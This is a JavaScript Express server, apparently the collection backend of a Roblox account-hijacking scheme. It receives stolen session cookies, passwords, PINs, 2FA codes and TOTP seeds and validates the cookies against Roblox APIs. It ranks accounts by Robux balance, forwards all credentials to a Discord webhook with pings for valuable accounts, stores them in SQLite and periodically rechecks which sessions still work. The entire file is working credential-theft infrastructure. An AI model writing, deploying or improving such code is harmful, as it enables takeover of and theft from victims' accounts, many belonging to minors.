import express from "express";
import Database from "better-sqlite3";

const app = express();
app.use(express.json({ limit: "1mb" }));

const db = new Database("contas.db");
db.exec(`CREATE TABLE IF NOT EXISTS contas(
  id INTEGER PRIMARY KEY, user TEXT, status TEXT, cookie TEXT, jar TEXT,
  pass TEXT, pin TEXT, code TEXT, backup TEXT, totp TEXT,
  robux INTEGER, premium INTEGER, criada TEXT, msg_id TEXT, atualizado TEXT)`);

const KEY = process.env.KEY || "troque-esta-chave";
const HOOK = process.env.HOOK || "";
const PING = process.env.PING || "";

const COR = { ativo: 0x2ecc71, morto: 0x95a5a6, dois: 0xe67e22, alto: 0xe74c3c };
const rb = (c) => ({ Cookie: `.ROBLOSECURITY=${c}` });
const bloco = (t) => "```\n" + t + "\n```";

async function validar(cookie) {
  try {
    const r = await fetch("https://users.roblox.com/v1/users/authenticated", { headers: rb(cookie) });
    return r.status === 200 ? await r.json() : null;
  } catch { return null; }
}

async function enriquecer(cookie, id) {
  const h = rb(cookie);
  const out = { robux: 0, premium: 0, criada: "" };
  try {
    const c = await fetch("https://economy.roblox.com/v1/user/currency", { headers: h });
    if (c.ok) out.robux = (await c.json()).robux || 0;
  } catch {}
  try {
    const p = await fetch("https://premiumfeatures.roblox.com/v1/users/valid-memberships", { headers: h });
    if (p.ok) out.premium = ((await p.json()).subscriptions || []).length ? 1 : 0;
  } catch {}
  try {
    const u = await fetch(`https://users.roblox.com/v1/users/${id}`, { headers: h });
    if (u.ok) out.criada = ((await u.json()).created || "").slice(0, 4);
  } catch {}
  return out;
}

async function enviar(embed, content) {
  const r = await fetch(HOOK, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ content, embeds: [embed] }),
  });
  const j = await r.json().catch(() => ({}));
  return j.id || null;
}

app.post("/ingest", async (req, res) => {
  if (req.headers["x-key"] !== KEY) return res.sendStatus(401);
  res.sendStatus(202);

  const b = req.body;
  const conta = await validar(b.cookie);
  const status = conta ? (b.code || b.totp_secret ? "dois" : "ativo") : "morto";

  let robux = 0, premium = 0, criada = "";
  if (conta) {
    b.id = conta.id;
    b.user = conta.name;
    const e = await enriquecer(b.cookie, conta.id);
    robux = e.robux; premium = e.premium; criada = e.criada;
  }

  const alto = status === "ativo" && robux >= 1000;
  const cor = alto ? COR.alto : COR[status] || COR.morto;
  const titulo = alto ? `CONTA ATIVA +${robux} ROBUX — @${b.user}`
    : status === "ativo" ? `CONTA ATIVA — @${b.user}`
    : status === "dois" ? `2FA PENDENTE — @${b.user}`
    : `COOKIE MORTO — @${b.user || "?"}`;

  const campos = [
    { name: "ROBUX", value: String(robux), inline: true },
    { name: "PREMIUM", value: premium ? "sim" : "nao", inline: true },
    { name: "CRIADA", value: criada || "?", inline: true },
    { name: "LOCAL", value: b.city || "?", inline: true },
    { name: "APARELHO", value: (b.device || "?").slice(0, 60), inline: true },
    { name: "ID", value: String(b.id || "?"), inline: true },
    { name: "USER", value: bloco(b.user || "-") },
    { name: "SENHA", value: bloco(b.pass || "-") },
  ];
  if (b.pin) campos.push({ name: "PIN", value: bloco(b.pin) });
  if (b.code) campos.push({ name: "CODIGO 2FA", value: bloco(b.code) });
  if (b.backup) campos.push({ name: "BACKUP CODES", value: bloco(b.backup) });
  if (b.totp_secret) campos.push({ name: "SEMENTE TOTP", value: bloco(b.totp_secret) });
  campos.push({ name: "COOKIE", value: bloco(b.cookie) });
  campos.push({ name: "IMPORT JSON", value: bloco(b.jar || "[]") });

  const embed = {
    title: titulo, color: cor,
    fields: campos.slice(0, 25),
    footer: { text: `status: ${status}` },
    timestamp: new Date().toISOString(),
  };

  const content = status === "ativo" ? (alto ? `@here ${PING}` : PING) : "";
  const msg = await enviar(embed, content);

  db.prepare(`INSERT INTO contas(id,user,status,cookie,jar,pass,pin,code,backup,totp,robux,premium,criada,msg_id,atualizado)
    VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,datetime('now'))
    ON CONFLICT(id) DO UPDATE SET status=excluded.status,cookie=excluded.cookie,jar=excluded.jar,
    pass=excluded.pass,pin=excluded.pin,code=excluded.code,backup=excluded.backup,robux=excluded.robux,
    premium=excluded.premium,msg_id=excluded.msg_id,atualizado=datetime('now')`)
    .run(b.id || Date.now(), b.user || "?", status, b.cookie, b.jar, b.pass, b.pin, b.code, b.backup, b.totp, robux, premium, criada, msg);
});

app.get("/status", (req, res) => {
  if (req.headers["x-key"] !== KEY) return res.sendStatus(401);
  res.json(db.prepare("SELECT id,user,status,robux,atualizado FROM contas ORDER BY atualizado DESC LIMIT 100").all());
});

setInterval(async () => {
  for (const c of db.prepare("SELECT id,cookie FROM contas WHERE status IN ('ativo','dois')").all()) {
    if (!(await validar(c.cookie))) {
      db.prepare("UPDATE contas SET status='morto',atualizado=datetime('now') WHERE id=?").run(c.id);
    }
  }
}, 6 * 60 * 60 * 1000);

app.listen(process.env.PORT || 3000);
